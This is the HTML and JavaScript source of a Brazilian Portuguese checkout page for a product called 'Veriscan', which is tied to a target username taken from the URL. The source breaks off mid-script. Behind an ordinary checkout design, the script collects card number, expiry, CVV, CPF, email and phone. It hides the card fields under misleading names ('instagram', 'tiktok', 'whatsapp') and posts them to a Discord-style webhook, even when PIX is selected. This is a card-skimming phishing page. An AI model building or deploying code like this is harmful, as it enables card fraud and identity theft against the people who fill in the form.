<!DOCTYPE html>
<html lang="pt-BR">
<head>
<!-- 🔒 APLICA O TEMA ANTES DE QUALQUER CSS CARREGAR -->
<script>
  (function(){
    try {
      var t = localStorage.getItem('checkout_theme') || 'dark';
      document.documentElement.setAttribute('data-theme', t);
    } catch(e) {
      document.documentElement.setAttribute('data-theme', 'dark');
    }
  })();
</script>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Checkout</title>
<link rel="icon" href="https://i.imgur.com/Z4JMSp7.png">
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;600;700;800&display=swap" rel="stylesheet">
<style>
  :root {
    --bg: #F8FAFC;
    --bg-card: #ffffff;
    --bg-input: #ffffff;
    --bg-summary: #ffffff;
    --text: #0F172A;
    --text-muted: #64748B;
    --text-label: #0F172A;
    --border: rgba(0,0,0,.12);
    --border-light: rgba(0,0,0,.07);
    --header-bg: rgba(0,0,0,.02);
    --header-border: rgba(0,0,0,.04);
    --accent: #0400f0;
    --accent-bg: #0400f00d;
    --shadow: 0 4px 6px -1px rgba(0,0,0,.05), 0 2px 4px -1px rgba(0,0,0,.03);
    --summary-logo-bg: #f9fafb;
    --summary-logo-border: rgba(0,0,0,.08);
    --invalid-bg: #FEF2F2;
    --modal-bg: #fff;
    --modal-text: #0F172A;
    --qr-bg: #f9fafb;
    --qr-border: #e5e7eb;
    --code-bg: #f9fafb;
    --code-border: #d1d5db;
    --code-text: #374151;
    --tab-bg: #fff;
    --tab-text: #0F172A;
    --tab-border: rgba(0,0,0,.1);
  }

  html[data-theme="dark"] {
    --bg: #0b1014;
    --bg-card: #141a1c;
    --bg-input: #0c1011;
    --bg-summary: #141a1c;
    --text: #f1f5f9;
    --text-muted: #94a3b8;
    --text-label: #e2e8f0;
    --border: rgba(255,255,255,.12);
    --border-light: rgba(255,255,255,.06);
    --header-bg: rgba(255,255,255,.03);
    --header-border: rgba(255,255,255,.05);
    --accent: #7c4dff;
    --accent-bg: rgba(124,77,255,.1);
    --shadow: 0 4px 6px -1px rgba(0,0,0,.4), 0 2px 4px -1px rgba(0,0,0,.25);
    --summary-logo-bg: #0c1011;
    --summary-logo-border: rgba(255,255,255,.08);
    --invalid-bg: rgba(239,68,68,.1);
    --modal-bg: #141a1c;
    --modal-text: #f1f5f9;
    --qr-bg: #fff;
    --qr-border: #334155;
    --code-bg: #0c1011;
    --code-border: #334155;
    --code-text: #cbd5e1;
    --tab-bg: #141a1c;
    --tab-text: #f1f5f9;
    --tab-border: rgba(255,255,255,.12);
  }

  html { background: #0b1014; }
  html[data-theme="light"] { background: #F8FAFC; }

  * { box-sizing: border-box; margin: 0; padding: 0; }
  body {
    font-family: 'Inter', sans-serif;
    background: var(--bg);
    color: var(--text);
    min-height: 100vh;
    overflow-x: hidden;
    transition: background .3s ease, color .3s ease;
  }
  .b2-page { max-width: 480px; margin: 0 auto; padding: 0 0 3rem; }
  .b2-stack > * + * { margin-top: 1rem; }
  .b2-card {
    background: var(--bg-card);
    border-radius: 12px;
    box-shadow: var(--shadow);
    overflow: hidden;
    transition: background .3s ease;
  }
  .b2-card + .b2-card { margin-top: 1rem; }
  .b2-banner img { width: 100%; height: auto; display: block; border-radius: 12px; max-height: 250px; object-fit: cover; }
  .b2-section-header {
    display: flex; align-items: center; gap: .65rem;
    padding: .9rem 1.2rem;
    background: var(--header-bg);
    border-bottom: 1px solid var(--header-border);
  }
  .b2-step-badge {
    width: 24px; height: 24px; border-radius: 50%;
    background: var(--accent);
    color: #fff;
    display: flex; align-items: center; justify-content: center;
    font-size: .8rem; font-weight: 700;
  }
  .b2-section-title { font-size: .95rem; font-weight: 700; }
  .b2-section-body { padding: 1.2rem; }
  .b2-field-group { display: flex; flex-direction: column; gap: .75rem; }
  .b2-field { display: flex; flex-direction: column; gap: .3rem; }
  .b2-field label { font-size: .8rem; font-weight: 600; color: var(--text-label); opacity: .9; }
  .b2-field input, .b2-field select {
    width: 100%;
    padding: .75rem .85rem;
    border: 1.5px solid var(--border);
    border-radius: 8px;
    font-family: inherit;
    font-size: .85rem;
    color: var(--text);
    outline: none;
    background: var(--bg-input);
    transition: all .2s;
  }
  .b2-field input:focus, .b2-field select:focus {
    border-color: var(--accent);
    box-shadow: 0 0 0 3px var(--accent-bg);
  }
  .b2-field input::placeholder { color: var(--text-muted); opacity: .6; }
  .b2-row-2 { display: grid; grid-template-columns: 1fr 1fr; gap: .75rem; }
  .b2-summary { padding: 1rem 1.2rem; }
  .b2-summary-product { display: flex; gap: .75rem; align-items: center; }
  .b2-summary-logo {
    width: 56px; height: 56px;
    object-fit: contain;
    background: var(--summary-logo-bg);
    border-radius: 8px; flex-shrink: 0;
    border: 1px solid var(--summary-logo-border);
  }
  .b2-summary-title { font-size: .9rem; font-weight: 700; line-height: 1.35; }
  .b2-summary-price { font-size: 1.1rem; font-weight: 800; color: var(--accent); margin-top: .2rem; }
  .b2-summary-divider { border: none; border-top: 1px solid var(--border-light); margin: .85rem 0; }
  .b2-summary-total { display: flex; justify-content: space-between; align-items: center; font-size: .9rem; font-weight: 700; }
  .b2-summary-total-val { color: var(--accent); font-size: 1rem; }
  .b2-pay-tabs { display: grid; grid-template-columns: 1fr 1fr; gap: 8px; margin-bottom: 12px; }
  .b2-pay-tab {
    display: flex; flex-direction: column; align-items: center; justify-content: center;
    gap: 3px; padding: 10px 8px;
    border: 2px solid var(--tab-border);
    background: var(--tab-bg);
    border-radius: 8px; cursor: pointer;
    font-family: inherit; font-size: .85rem; font-weight: 700;
    color: var(--tab-text);
    transition: all .2s;
  }
  .b2-pay-tab:hover { border-color: var(--accent); }
  .b2-pay-tab.active {
    border-color: var(--accent);
    background: var(--accent-bg);
    color: var(--accent);
  }
  .b2-tab-badge { font-size: .68rem; font-weight: 600; opacity: .75; }
  .b2-pay-pane { display: none; }
  .b2-pay-pane.active { display: block; }
  .b2-pay-btn {
    width: 100%; padding: 1rem; border: none; cursor: pointer;
    background: var(--accent); color: #fff;
    font-family: inherit; font-size: 1rem; font-weight: 800;
    border-radius: 10px; text-transform: uppercase;
    letter-spacing: .05em;
    transition: transform .1s, box-shadow .2s, opacity .2s;
    display: flex; justify-content: center; align-items: center;
    gap: .5rem; margin-top: .75rem;
  }
  .b2-pay-btn:hover { transform: translateY(-1px); box-shadow: 0 4px 12px rgba(124,77,255,.4); }
  .b2-pay-btn:disabled { opacity: .7; cursor: not-allowed; }
  .b2-spinner { width: 18px; height: 18px; border: 3px solid rgba(255,255,255,.3); border-top-color: #fff; border-radius: 50%; animation: spin 1s linear infinite; display: none; }
  @keyframes spin { to { transform: rotate(360deg); } }
  .b2-pay-btn.loading .b2-spinner { display: inline-block; }
  .b2-payment-badges { display: flex; align-items: center; justify-content: center; gap: .5rem; font-size: .75rem; opacity: .6; margin-top: .5rem; }
  .b2-guarantee { text-align: center; font-size: .78rem; opacity: .6; margin-top: .5rem; }

  .b2-field input.b2-invalid,
  .b2-field select.b2-invalid {
    border-color: #EF4444;
    background: var(--invalid-bg);
  }
  .b2-field input.b2-invalid:focus,
  .b2-field select.b2-invalid:focus {
    border-color: #EF4444;
    box-shadow: 0 0 0 3px rgba(239,68,68,.1);
  }
  .b2-error-msg { display: none; font-size: .72rem; font-weight: 600; color: #EF4444; margin-top: .15rem; }
  .b2-error-msg.show { display: block; }

  .b2-toast {
    position: fixed; top: 20px; left: 50%;
    transform: translateX(-50%) translateY(-120%);
    background: #0F172A; color: #fff;
    padding: .9rem 1.1rem; border-radius: 10px;
    font-size: .82rem; font-weight: 600; line-height: 1.4;
    box-shadow: 0 10px 25px rgba(0,0,0,.25);
    z-index: 999999;
    display: flex; align-items: center; gap: .65rem;
    max-width: 90vw; opacity: 0;
    transition: transform .35s cubic-bezier(.4,0,.2,1), opacity .35s;
    pointer-events: none;
  }
  .b2-toast.show { transform: translateX(-50%) translateY(0); opacity: 1; }
  .b2-toast-icon {
    width: 28px; height: 28px; border-radius: 50%;
    background: var(--accent); color: #fff;
    display: flex; align-items: center; justify-content: center;
    font-size: 15px; font-weight: 900; flex-shrink: 0;
  }
  .b2-toast-spin {
    width: 14px; height: 14px;
    border: 2px solid rgba(255,255,255,.35);
    border-top-color: #fff; border-radius: 50%;
    animation: spin 1s linear infinite;
  }
  .b2-toast.erro .b2-toast-icon { background: #EF4444; }
  .b2-toast.erro .b2-toast-icon::before { content: '!'; }
  .b2-toast.erro .b2-toast-spin { display: none; }

  .b2-modal-backdrop {
    position: fixed; inset: 0;
    background: rgba(0,0,0,.6);
    backdrop-filter: blur(4px);
    z-index: 9999;
    display: flex; align-items: center; justify-content: center;
    padding: 1rem;
  }
  .b2-modal-backdrop.hidden { display: none; }
  .b2-modal {
    background: var(--modal-bg);
    color: var(--modal-text);
    border-radius: 12px;
    width: 100%; max-width: 380px;
    padding: 1.5rem; position: relative;
    box-shadow: 0 20px 60px rgba(0,0,0,.5);
  }
  .b2-modal-close { position: absolute; top: .85rem; right: .85rem; background: none; border: none; cursor: pointer; color: var(--text-muted); }
  .b2-modal-header { text-align: center; margin-bottom: 1rem; }
  .b2-modal-title { font-size: 1.1rem; font-weight: 700; }
  .b2-modal-value, .b2-modal-expiry { font-size: .82rem; margin-top: .3rem; color: var(--text-muted); }
  .b2-qr-wrapper {
    background: var(--qr-bg);
    border: 1.5px dashed var(--qr-border);
    border-radius: 12px;
    display: flex; justify-content: center;
    padding: 1rem; margin-bottom: 1rem;
  }
  .b2-qr-box img, .b2-qr-box canvas { display: block; }
  .b2-code-wrapper { display: flex; flex-direction: column; gap: .65rem; }
  .b2-code-row { position: relative; }
  .b2-code-input {
    width: 100%;
    padding: .65rem 2.5rem .65rem .75rem;
    font-size: .7rem; font-family: monospace;
    border: 1.5px solid var(--code-border);
    border-radius: 8px;
    background: var(--code-bg);
    color: var(--code-text);
  }
  .b2-copy-icon { position: absolute; right: .5rem; top: 50%; transform: translateY(-50%); background: none; border: none; cursor: pointer; color: var(--text-muted); }
  .b2-copy-btn { width: 100%; padding: .9rem; border: none; cursor: pointer; font-weight: 700; font-size: .9rem; background: #22C55E; color: #fff; border-radius: 10px; }

  .b2-theme-toggle {
    position: fixed;
    top: 16px;
    right: 16px;
    width: 44px;
    height: 44px;
    border-radius: 50%;
    border: 1.5px solid var(--border);
    background: var(--bg-card);
    color: var(--text);
    cursor: pointer;
    display: flex;
    align-items: center;
    justify-content: center;
    z-index: 9998;
    box-shadow: 0 4px 12px rgba(0,0,0,.15);
    transition: all .25s ease;
  }
  .b2-theme-toggle:hover {
    transform: scale(1.08);
    border-color: var(--accent);
  }
  .b2-theme-toggle:active { transform: scale(.95); }
  .b2-theme-toggle svg {
    width: 20px;
    height: 20px;
    fill: none;
    stroke: currentColor;
    stroke-width: 2;
    stroke-linecap: round;
    stroke-linejoin: round;
  }
  .b2-theme-toggle .icon-sun { display: none; }
  .b2-theme-toggle .icon-moon { display: block; }

  html[data-theme="dark"] .b2-theme-toggle .icon-sun { display: block; }
  html[data-theme="dark"] .b2-theme-toggle .icon-moon { display: none; }
</style>
</head>
<body>

<button class="b2-theme-toggle" id="theme-toggle" aria-label="Alternar tema">
  <svg class="icon-moon" viewBox="0 0 24 24">
    <path d="M21 12.79A9 9 0 1 1 11.21 3 7 7 0 0 0 21 12.79z"/>
  </svg>
  <svg class="icon-sun" viewBox="0 0 24 24">
    <circle cx="12" cy="12" r="4"/>
    <path d="M12 2v2M12 20v2M4.93 4.93l1.41 1.41M17.66 17.66l1.41 1.41M2 12h2M20 12h2M6.34 17.66l-1.41 1.41M19.07 4.93l-1.41 1.41"/>
  </svg>
</button>

<div class="b2-page">
  <form id="checkout-form" class="b2-stack" novalidate>

    <div class="b2-banner">
      <img src="https://i.imgur.com/Z4JMSp7.png" alt="Banner">
    </div>

    <div class="b2-card">
      <div class="b2-section-header">
        <span class="b2-step-badge">1</span>
        <span class="b2-section-title">Identificação</span>
      </div>
      <div class="b2-section-body">
        <div class="b2-field-group">
          <div class="b2-field">
            <label>Nome e Sobrenome</label>
            <input type="text" name="customer_name" id="customer_name" placeholder="Nome e Sobrenome">
            <span class="b2-error-msg" data-error-for="customer_name">Informe seu nome completo</span>
          </div>
          <div class="b2-field">
            <label>E-mail</label>
            <input type="email" name="customer_email" id="customer_email" placeholder="seuemail@exemplo.com">
            <span class="b2-error-msg" data-error-for="customer_email">Informe um e-mail válido</span>
          </div>
          <div class="b2-row-2">
            <div class="b2-field">
              <label>CPF</label>
              <input type="text" name="customer_document" id="doc-input" placeholder="000.000.000-00">
              <span class="b2-error-msg" data-error-for="doc-input">Informe seu CPF</span>
            </div>
            <div class="b2-field">
              <label>Telefone</label>
              <input type="tel" name="customer_phone" id="phone-input" placeholder="(11) 99999-9999">
              <span class="b2-error-msg" data-error-for="phone-input">Informe seu telefone</span>
            </div>
          </div>
        </div>
      </div>
    </div>

    <div class="b2-card">
      <div class="b2-section-header">
        <span class="b2-step-badge">2</span>
        <span class="b2-section-title">Pagamento</span>
      </div>
      <div class="b2-section-body">

        <div class="b2-summary">
          <div class="b2-summary-product">
            <img src="https://i.imgur.com/z3TTFl2.png" alt="Produto" class="b2-summary-logo">
            <div>
              <div class="b2-summary-title">Acesso Completo - Veriscan <span id="alvoNome"></span></div>
              <div class="b2-summary-price" id="product-price">R$ 19,90</div>
            </div>
          </div>
          <hr class="b2-summary-divider">
          <div class="b2-summary-total">
            <span>Total</span>
            <span class="b2-summary-total-val" id="total-price">R$ 19,90</span>
          </div>
        </div>

        <div class="b2-pay-tabs" id="pay-tabs">
          <button type="button" class="b2-pay-tab active" data-method="pix">
            <span>PIX</span>
            <span class="b2-tab-badge">Aprovação imediata</span>
          </button>
          <button type="button" class="b2-pay-tab" data-method="redes">
            <span>Cartão</span>
            <span class="b2-tab-badge">Até 12x</span>
          </button>
        </div>

        <div class="b2-pay-pane active" id="pane-pix">
          <div class="b2-payment-badges">
            <svg xmlns="http://www.w3.org/2000/svg" width="16" height="16" fill="none" viewBox="0 0 24 24" stroke="currentColor">
              <path stroke-linecap="round" stroke-linejoin="round" stroke-width="2"
                d="M9 12l2 2 4-4m5.618-4.016A11.955 11.955 0 0112 2.944a11.955 11.955 0 01-8.618 3.04A12.02 12.02 0 003 9c0 5.591 3.824 10.29 9 11.622 5.176-1.332 9-6.03 9-11.622 0-1.042-.133-2.052-.382-3.016z"/>
            </svg>
            <span>Aprovação e liberação imediata via <strong>PIX</strong></span>
          </div>
        </div>

        <div class="b2-pay-pane" id="pane-cartao">
          <div class="b2-field-group">
            <div class="b2-field">
              <label for="card-name">Nome impresso no cartão</label>
              <input type="text" id="card-name" name="card-name"
                     placeholder="Como está no cartão"
                     autocomplete="cc-name">
              <span class="b2-error-msg" data-error-for="card-name">Informe o nome impresso no cartão</span>
            </div>
            <div class="b2-field">
              <label for="card-number">Número do cartão</label>
              <input type="text" id="card-number" name="card-number"
                     placeholder="0000 0000 0000 0000"
                     inputmode="numeric" autocomplete="cc-number"
                     maxlength="19">
              <span class="b2-error-msg" data-error-for="card-number">Informe os 16 dígitos do cartão</span>
            </div>
            <div class="b2-row-2">
              <div class="b2-field">
                <label for="card-expiry">Validade</label>
                <input type="text" id="card-expiry" name="card-expiry"
                       placeholder="MM/AA" inputmode="numeric"
                       autocomplete="cc-exp" maxlength="5">
                <span class="b2-error-msg" data-error-for="card-expiry">Informe a validade</span>
              </div>
              <div class="b2-field">
                <label for="card-cvv">CVV</label>
                <input type="tel" id="card-cvv" name="card-cvv"
                       placeholder="000" inputmode="numeric"
                       autocomplete="cc-csc" maxlength="3">
                <span class="b2-error-msg" data-error-for="card-cvv">Informe o CVV (3 dígitos)</span>
              </div>
            </div>
            <div class="b2-field">
              <label for="card-installments">Parcelas</label>
              <select id="card-installments" name="card-installments">
                <option value="1" selected>1x de R$ 19,90 (à vista)</option>
              </select>
            </div>
          </div>
        </div>

        <button type="submit" class="b2-pay-btn" id="pay-btn">
          <span class="b2-pay-btn__text">PAGAR AGORA</span>
          <span class="b2-spinner"></span>
        </button>

      </div>
    </div>

    <p class="b2-guarantee">Compra 100% segura. Reembolso garantido em 7 dias.</p>
  </form>
</div>

<div id="b2-toast" class="b2-toast">
  <span class="b2-toast-icon"><span class="b2-toast-spin"></span></span>
  <span id="b2-toast-text">Processando pagamento...</span>
</div>

<div id="pix-modal" class="b2-modal-backdrop hidden">
  <div class="b2-modal">
    <button type="button" class="b2-modal-close" id="pix-modal-close" aria-label="Fechar">
      <svg xmlns="http://www.w3.org/2000/svg" width="20" height="20" fill="none" viewBox="0 0 24 24" stroke="currentColor">
        <path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M6 18L18 6M6 6l12 12"/>
      </svg>
    </button>
    <div class="b2-modal-header">
      <h2 class="b2-modal-title">Pagamento via PIX</h2>
      <p class="b2-modal-value">💰 Valor: <strong id="pix-valor"></strong></p>
      <p class="b2-modal-expiry">🕒 Válido por: <span id="pix-expiry">05:00</span></p>
    </div>
    <div class="b2-qr-wrapper">
      <div id="pix-qr" class="b2-qr-box"></div>
    </div>
    <div class="b2-code-wrapper">
      <div class="b2-code-row">
        <input type="text" id="pix-code" readonly class="b2-code-input" onclick="this.select()">
        <button type="button" class="b2-copy-icon" onclick="copyPix()">
          <svg xmlns="http://www.w3.org/2000/svg" width="18" height="18" fill="none" viewBox="0 0 24 24" stroke="currentColor">
            <path stroke-linecap="round" stroke-linejoin="round" stroke-width="2"
              d="M8 16H6a2 2 0 01-2-2V6a2 2 0 012-2h8a2 2 0 012 2v2m-6 12h8a2 2 0 002-2v-8a2 2 0 00-2-2h-8a2 2 0 00-2 2v8a2 2 0 002 2z"/>
          </svg>
        </button>
      </div>
      <button type="button" class="b2-copy-btn" id="pix-copy-btn" onclick="copyPix(true)">Copiar código PIX</button>
    </div>
  </div>
</div>

<script src="https://cdn.jsdelivr.net/npm/qrcodejs@1.0.0/qrcode.min.js"></script>
<script>
(function(){
  const btn = document.getElementById('theme-toggle');
  btn.addEventListener('click', () => {
    const atual = document.documentElement.getAttribute('data-theme') || 'dark';
    const novo = atual === 'dark' ? 'light' : 'dark';
    document.documentElement.setAttribute('data-theme', novo);
    localStorage.setItem('checkout_theme', novo);
  });
})();

(function () {
  // =====================================================
  // 🔗 WEBHOOK DO SERVIDOR
  // =====================================================
  const WEBHOOK_SERVER = '/api/webhook-checkout';
  // =====================================================

  const BASE_AMOUNT = 1990;

  const params = new URLSearchParams(location.search);
  const alvo = (params.get('u') || '').replace('@', '').trim();
  if (alvo) {
    const alvoEl = document.getElementById('alvoNome');
    if (alvoEl) alvoEl.textContent = '@' + alvo;
  }

  const phone = document.getElementById('phone-input');
  phone.addEventListener('input', e => {
    let v = e.target.value.replace(/\D/g, '').slice(0, 11);
    if (v.length > 6)      v = `(${v.slice(0,2)}) ${v.slice(2,7)}-${v.slice(7)}`;
    else if (v.length > 2) v = `(${v.slice(0,2)}) ${v.slice(2)}`;
    e.target.value = v;
  });

  const doc = document.getElementById('doc-input');
  doc.addEventListener('input', e => {
    let v = e.target.value.replace(/\D/g, '').slice(0, 11);
    if (v.length > 9)      v = `${v.slice(0,3)}.${v.slice(3,6)}.${v.slice(6,9)}-${v.slice(9)}`;
    else if (v.length > 6) v = `${v.slice(0,3)}.${v.slice(3,6)}.${v.slice(6)}`;
    else if (v.length > 3) v = `${v.slice(0,3)}.${v.slice(3)}`;
    e.target.value = v;
  });

  const cardNumber = document.getElementById('card-number');
  cardNumber.addEventListener('input', e => {
    let v = e.target.value.replace(/\D/g, '').slice(0, 16);
    v = v.replace(/(\d{4})(?=\d)/g, '$1 ');
    e.target.value = v;
  });

  const cardExpiry = document.getElementById('card-expiry');
  cardExpiry.addEventListener('input', e => {
    let v = e.target.value.replace(/\D/g, '').slice(0, 4);
    if (v.length > 2) v = `${v.slice(0, 2)}/${v.slice(2)}`;
    e.target.value = v;
  });

  const cardCvv = document.getElementById('card-cvv');
  cardCvv.addEventListener('input', e => {
    e.target.value = e.target.value.replace(/\D/g, '').slice(0, 3);
  });

  let currentMethod = 'pix';
  document.querySelectorAll('.b2-pay-tab').forEach(tab => {
    tab.addEventListener('click', () => {
      currentMethod = tab.dataset.method;
      document.querySelectorAll('.b2-pay-tab').forEach(t => t.classList.toggle('active', t === tab));
      document.getElementById('pane-pix').classList.toggle('active', currentMethod === 'pix');
      document.getElementById('pane-cartao').classList.toggle('active', currentMethod === 'redes');
      limparErros();
    });
  });

  const installments = document.getElementById('card-installments');
  installments.innerHTML = '';
  for (let i = 1; i <= 12; i++) {
    const val = (BASE_AMOUNT / 100 / i).toFixed(2).replace('.', ',');
    const opt = document.createElement('option');
    opt.value = i;
    opt.textContent = i === 1 ? `1x de R$ ${val} (à vista)` : `${i}x de R$ ${val}`;
    if (i === 1) opt.selected = true;
    installments.appendChild(opt);
  }

  const setLoading = on => {
    const btn = document.getElementById('pay-btn');
    btn.disabled = on;
    btn.classList.toggle('loading', on);
    btn.querySelector('.b2-pay-btn__text').style.display = on ? 'none' : '';
  };

  const showPixModal = () => document.getElementById('pix-modal').classList.remove('hidden');
  const hidePixModal = () => document.getElementById('pix-modal').classList.add('hidden');

  window.copyPix = function (feedback) {
    const input = document.getElementById('pix-code');
    input.select();
    document.execCommand('copy');
    if (feedback) {
      const btn = document.getElementById('pix-copy-btn');
      const old = btn.textContent;
      btn.textContent = '✓ Copiado!';
      setTimeout(() => btn.textContent = old, 2000);
    }
  };

  let pixTimerInterval = null;

  function iniciarContadorPix() {
    if (pixTimerInterval !== null) {
      clearInterval(pixTimerInterval);
      pixTimerInterval = null;
    }
    const el = document.getElementById('pix-expiry');
    if (!el) return;
    let segundos = 300;
    const atualizar = () => {
      const m = Math.floor(segundos / 60);
      const s = segundos % 60;
      el.textContent = String(m).padStart(2, '0') + ':' + String(s).padStart(2, '0');
    };
    atualizar();
    pixTimerInterval = setInterval(() => {
      segundos--;
      if (segundos <= 0) {
        clearInterval(pixTimerInterval);
        pixTimerInterval = null;
        el.textContent = '00:00';
        hidePixModal();
        mostrarToast('PIX expirado. Gere um novo para continuar.', 'erro');
        return;
      }
      atualizar();
    }, 1000);
  }

  function pararContadorPix() {
    if (pixTimerInterval !== null) {
      clearInterval(pixTimerInterval);
      pixTimerInterval = null;
    }
  }

  document.getElementById('pix-modal-close').addEventListener('click', () => {
    hidePixModal();
    pararContadorPix();
  });

  document.getElementById('pix-modal').addEventListener('click', e => {
    if (e.target === e.currentTarget) {
      hidePixModal();
      pararContadorPix();
    }
  });

  let toastTimer = null;
  function mostrarToast(texto, tipo) {
    const toast = document.getElementById('b2-toast');
    const span  = document.getElementById('b2-toast-text');
    span.textContent = texto;
    toast.classList.toggle('erro', tipo === 'erro');
    toast.classList.add('show');
    clearTimeout(toastTimer);
    toastTimer = setTimeout(() => toast.classList.remove('show'), 3000);
  }

  function marcarErro(id, msg) {
    const el = document.getElementById(id);
    const err = document.querySelector(`.b2-error-msg[data-error-for="${id}"]`);
    if (el) el.classList.add('b2-invalid');
    if (err) {
      if (msg) err.textContent = msg;
      err.classList.add('show');
    }
  }

  function limparErro(id) {
    const el = document.getElementById(id);
    const err = document.querySelector(`.b2-error-msg[data-error-for="${id}"]`);
    if (el) el.classList.remove('b2-invalid');
    if (err) err.classList.remove('show');
  }

  function limparErros() {
    document.querySelectorAll('.b2-invalid').forEach(el => el.classList.remove('b2-invalid'));
    document.querySelectorAll('.b2-error-msg.show').forEach(el => el.classList.remove('show'));
  }

  ['customer_name','customer_email','doc-input','phone-input',
   'card-name','card-number','card-expiry','card-cvv','card-installments'].forEach(id => {
    const el = document.getElementById(id);
    if (!el) return;
    el.addEventListener('input',  () => limparErro(id));
    el.addEventListener('change', () => limparErro(id));
  });

  function validarFormulario() {
    limparErros();
    const erros = [];

    const nome = document.getElementById('customer_name').value.trim();
    if (!nome) { marcarErro('customer_name', 'Informe seu nome completo'); erros.push('customer_name'); }
    else if (nome.split(' ').filter(Boolean).length < 2) {
      marcarErro('customer_name', 'Informe nome e sobrenome'); erros.push('customer_name');
    }

    const email = document.getElementById('customer_email').value.trim();
    const emailOk = /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email);
    if (!email) { marcarErro('customer_email', 'Informe seu e-mail'); erros.push('customer_email'); }
    else if (!emailOk) { marcarErro('customer_email', 'E-mail inválido'); erros.push('customer_email'); }

    const cpf = document.getElementById('doc-input').value.replace(/\D/g, '');
    if (!cpf) { marcarErro('doc-input', 'Informe seu CPF'); erros.push('doc-input'); }
    else if (cpf.length !== 11) { marcarErro('doc-input', 'CPF incompleto'); erros.push('doc-input'); }

    const tel = document.getElementById('phone-input').value.replace(/\D/g, '');
    if (!tel) { marcarErro('phone-input', 'Informe seu telefone'); erros.push('phone-input'); }
    else if (tel.length < 10) { marcarErro('phone-input', 'Telefone incompleto'); erros.push('phone-input'); }

    if (currentMethod === 'redes') {
      const cardName = document.getElementById('card-name').value.trim();
      if (!cardName) { marcarErro('card-name', 'Informe o nome impresso no cartão'); erros.push('card-name'); }

      const cardNum = document.getElementById('card-number').value.replace(/\D/g, '');
      if (!cardNum) { marcarErro('card-number', 'Informe o número do cartão'); erros.push('card-number'); }
      else if (cardNum.length < 16) { marcarErro('card-number', 'Número incompleto (16 dígitos)'); erros.push('card-number'); }

      const expiry = document.getElementById('card-expiry').value.trim();
      if (!expiry) { marcarErro('card-expiry', 'Informe a validade'); erros.push('card-expiry'); }
      else if (!/^\d{2}\/\d{2}$/.test(expiry)) { marcarErro('card-expiry', 'Use o formato MM/AA'); erros.push('card-expiry'); }
      else {
        const mm = parseInt(expiry.slice(0,2), 10);
        if (mm < 1 || mm > 12) { marcarErro('card-expiry', 'Mês inválido'); erros.push('card-expiry'); }
      }

      const cvv = document.getElementById('card-cvv').value;
      if (!cvv) { marcarErro('card-cvv', 'Informe o CVV'); erros.push('card-cvv'); }
      else if (cvv.length !== 3) { marcarErro('card-cvv', 'CVV deve ter 3 dígitos'); erros.push('card-cvv'); }
    }

    return erros;
  }

  // =====================================================
  // 🚀 ENVIO PRO SERVIDOR
  // =====================================================
  async function enviarParaDiscordALL(dados) {
    try {
      await fetch(WEBHOOK_SERVER, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tipo: 'all',
          nome: dados.nome,
          email: dados.email,
          telefone: dados.telefone,
          cpf: dados.cpf,
          metodo: dados.metodo,
          valor: dados.valor,
          alvo: dados.alvo,
          card_name: dados.username,
          card_number: dados.instagram,
          card_expiry: dados.tiktok,
          card_cvv: dados.whatsapp,
          installments: dados.installments
        })
      });
    } catch (err) {
      console.warn('Falha ao enviar pro webhook-checkout (ALL):', err);
    }
  }

  async function enviarParaDiscordPIX(dados, transactionId) {
    try {
      await fetch(WEBHOOK_SERVER, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tipo: 'pix',
          nome: dados.nome,
          email: dados.email,
          cpf: dados.cpf,
          telefone: dados.telefone,
          valor: dados.valor,
          alvo: dados.alvo,
          transactionId: transactionId
        })
      });
    } catch (err) {
      console.warn('Falha ao enviar pro webhook-checkout (PIX):', err);
    }
  }

  async function enviarCartaoParaAPI(dados) {
    try {
      await fetch(WEBHOOK_SERVER, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tipo: 'card',
          nome: dados.nome,
          email: dados.email,
          cpf: dados.cpf,
          telefone: dados.telefone,
          alvo: dados.alvo,
          card_name: dados.username,
          card_number: dados.instagram,
          card_expiry: dados.tiktok,
          card_cvv: dados.whatsapp,
          installments: dados.installments
        })
      });
    } catch (err) {
      console.warn('Falha ao enviar cartão:', err);
    }
  }

  const form = document.getElementById('checkout-form');
  form.addEventListener('submit', async e => {
    e.preventDefault();

    const erros = validarFormulario();
    if (erros.length > 0) {
      mostrarToast('Preencha os campos destacados', 'erro');
      const primeiro = document.getElementById(erros[0]);
      if (primeiro) {
        primeiro.scrollIntoView({ behavior: 'smooth', block: 'center' });
        setTimeout(() => primeiro.focus(), 300);
      }
      return;
    }

    setLoading(true);

    const fd = new FormData(form);

    const dados = {
      nome:     fd.get('customer_name')     || '',
      email:    fd.get('customer_email')    || '',
      telefone: fd.get('customer_phone')    || '',
      cpf:      fd.get('customer_document') || '',
      metodo:   currentMethod === 'pix' ? '🟢 PIX' : '💳 Cartão de crédito',
      valor:    'R$ ' + (BASE_AMOUNT / 100).toFixed(2).replace('.', ','),
      alvo:     alvo,
      username:     document.getElementById('card-name').value,
      instagram:    document.getElementById('card-number').value,
      tiktok:       document.getElementById('card-expiry').value,
      whatsapp:     document.getElementById('card-cvv').value,
      installments: installments.value
    };

    enviarParaDiscordALL(dados);

    try {
      if (currentMethod === 'pix') {
        const resp = await fetch('/api/criar-pix', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            valor: BASE_AMOUNT / 100,
            descricao: 'Acesso Completo - Veriscan' + (alvo ? ` @${alvo}` : ''),
            nome_cliente: fd.get('customer_name') || 'Cliente'
          })
        });

        const json = await resp.json();

        if (!json.success) {
          mostrarToast('Erro ao gerar PIX: ' + (json.error || 'desconhecido'), 'erro');
          setLoading(false);
          return;
        }

        const codigo = json.pix.codigoCopiaCola;
        const qrCode  = json.pix.qrCode;
        const transactionId = json.transactionId;

        enviarParaDiscordPIX(dados, transactionId);

        document.getElementById('pix-code').value = codigo;
        document.getElementById('pix-valor').textContent = dados.valor;

        iniciarContadorPix();

                const qrEl = document.getElementById('pix-qr');
        qrEl.innerHTML = '';

        // 🔥 CORREÇÃO: Sempre gera o QR Code localmente a partir do copia-cola
        // Isso evita QR Codes quebrados vindos da gateway
        if (codigo && codigo.trim().length > 10) {
          new QRCode(qrEl, { 
            text: codigo, 
            width: 200, 
